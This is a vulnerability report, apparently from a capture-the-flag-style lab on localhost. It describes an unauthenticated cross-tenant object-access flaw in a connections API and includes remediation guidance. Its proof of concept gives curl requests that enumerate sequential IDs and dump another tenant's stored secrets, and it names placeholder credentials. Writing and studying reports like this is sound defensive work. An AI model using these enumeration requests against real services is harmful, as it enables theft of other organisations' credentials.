# Unauthenticated Cross-Tenant IDOR (BOLA) in /api/connections — tenant-b connection secrets disclosed

**ID**: unauthenticated_cross_tenant_idor_bola_in_api_conn
**Finding status**: SUSPECTED
**Severity**: HIGH (CVSS: 7.5)
**Vector**: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
**Target**: http://127.0.0.1:10638
**Date**: 2026-11-14 13:26:17
**Endpoint**: /api/connections/{connection_id}
**Method**: GET
**Flag**: `flag{<redacted>}`

## Overview
The "Private API Connections Store" service on port 10638 exposes connection objects through predictable, sequential identifiers using GET /api/connections/<id>. The endpoint performs no authentication and no tenant/ownership check on the object read.

The collection endpoint GET /api/connections openly lists every connection across both tenants (tenant-a and tenant-b). Reading a specific object (conn-1002, conn-1003) returns the full object including its stored `secret` field — credentials for third-party integrations belonging to tenant-b — even though the caller is unauthenticated and/or a member of tenant-a. Injecting an X-Tenant-ID header for tenant-a does not restrict the response, confirming the tenant claim in the request is entirely ignored for object-level authorization.

Control case: a non-existent identifier (conn-9999) returns 404 NotFound, proving the 200 responses on victim objects are genuine object reads and not a catch-all handler.

Evidence captured (reproduced identically across 2+ attempts):
  GET /api/connections/conn-1002
  -> 200 {"id":"conn-1002","name":"victim-sharepoint","secret":"<redacted> flag=flag{<redacted>}","tenant":"tenant-b"}

  GET /api/connections/conn-1003
  -> 200 {"id":"conn-1003","name":"victim-smtp","secret":"<redacted>","tenant":"tenant-b"}

  GET /api/connections/conn-9999
  -> 404 NotFound

  GET /api/connections
  -> 200 {"connections":[{"id":"conn-1001","name":"attacker-salesforce","tenant":"tenant-a"},
                          {"id":"conn-1002","name":"victim-sharepoint","tenant":"tenant-b"},
                          {"id":"conn-1003","name":"victim-smtp","tenant":"tenant-b"}]}

Impact: a remote unauthenticated attacker can enumerate and dump the integration secrets (SharePoint and SMTP credentials) of any tenant, leading to full compromise of those downstream integrations and capture of the scenario flag contained in the victim's secret value.

## Severity and CVSS
- **Base Score**: 7.5 (HIGH)
- **Vector**: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

## Classification
- **CWE**: CWE-639
- **OWASP**: API1:2023 - Broken Object Level Authorization

## Technical Details
Root cause is broken object-level authorization (BOLA): the handler resolves the requested connection by its identifier and serializes the full record, including the sensitive `secret` field, without verifying that the authenticated principal exists or that the object's `tenant` attribute matches the caller's tenant. Identifiers are sequential and human-guessable (conn-100X), so enumeration is trivial; additionally the collection endpoint itself returns metadata for all tenants, providing a ready-made index. Any tenant-scoping header supplied by the client (e.g. X-Tenant-ID) is treated as untrusted data or ignored rather than being derived from a verified server-side session, so no isolation boundary is enforced anywhere in the read path.

Fix: derive the tenant and subject from a verified session/token, filter every query by tenant_id = session.tenant_id AND owner scope, return 404 (not 403) on foreign objects, and never serialize secrets in list or detail responses (return masked/redacted values or require a separate privileged endpoint with re-authentication + audit logging).

## Proof of Concept
A control request to a non-existent object returns 404, establishing the read path behaves normally. Two requests for objects belonging to a different tenant (conn-1002, conn-1003) return 200 with the full record including the `secret` field, without supplying any credentials. The collection endpoint additionally lists both tenants' objects anonymously. Sending an X-Tenant-ID: tenant-a header does not restrict the response, proving tenant scoping is not enforced. Result was identical on repeated attempts, confirming causality, reproducibility and impact (unauthorized credential disclosure).

```
# PoC: tools/poc_idor_connections_cross_tenant.py  (no auth required)
# Control
curl -sS -i http://127.0.0.1:10638/api/connections/conn-9999
# -> HTTP/1.1 404 NotFound

# Cross-tenant object read (tenant-b asset, attacker is tenant-a/anonymous)
curl -sS -i http://127.0.0.1:10638/api/connections/conn-1002
# -> HTTP/1.1 200
# {"id":"conn-1002","name":"victim-sharepoint","secret":"<redacted> flag=flag{<redacted>}","tenant":"tenant-b"}

curl -sS http://127.0.0.1:10638/api/connections/conn-1003
# {"id":"conn-1003","name":"victim-smtp","secret":"<redacted>","tenant":"tenant-b"}

# Tenant header is ignored -> isolation not enforced
curl -sS -H "X-Tenant-ID: tenant-a" http://127.0.0.1:10638/api/connections/conn-1002
# -> 200 with tenant-b object

# Anonymous full index across tenants
curl -sS http://127.0.0.1:10638/api/connections
# {"connections":[{"id":"conn-1001","name":"attacker-salesforce","tenant":"tenant-a"},
#                 {"id":"conn-1002","name":"victim-sharepoint","tenant":"tenant-b"},
#                 {"id":"conn-1003","name":"victim-smtp","tenant":"tenant-b"}]}

# Automated verification (control 404 + victim 200 assertion)
python3 tools/poc_idor_connections_cross_tenant.py
# PASS: cross-tenant read of tenant-b connections succeeded with no authorization.
```

## Verification
- **Status**: EVIDENCE-GROUNDED
- **Note**: No automated runtime replay applies to this class; finding is grounded in the recorded session evidence and PoC above.

## Impact
Unauthenticated remote attacker obtains tenant-b's SharePoint and SMTP integration credentials (sp-secret-b, smtp-secret-b) plus the embedded flag flag{<redacted>}. This breaks tenant isolation, discloses credentials for downstream third-party services, and enables lateral compromise of victim integrations (mail relay abuse, document repository access).

## Remediation
1. Enforce authentication on /api/connections and /api/connections/{id}; reject anonymous callers.
2. Derive tenant from the verified session/token — never from a client-supplied header or parameter.
3. Apply object-level authorization on every read: query with a tenant_id filter (e.g. WHERE id = ? AND tenant_id = session.tenant_id) and return 404 for objects outside the caller's scope.
4. Remove the `secret` field from collection/detail responses; return a masked value (e.g. sp-****-b) and expose the real secret only via a re-authenticated, audited privileged endpoint.
5. Replace sequential IDs with unguessable identifiers (UUIDv4/ULID) as defense in depth.
6. Log and alert on cross-tenant access attempts (404 on foreign-object IDs from the same principal).
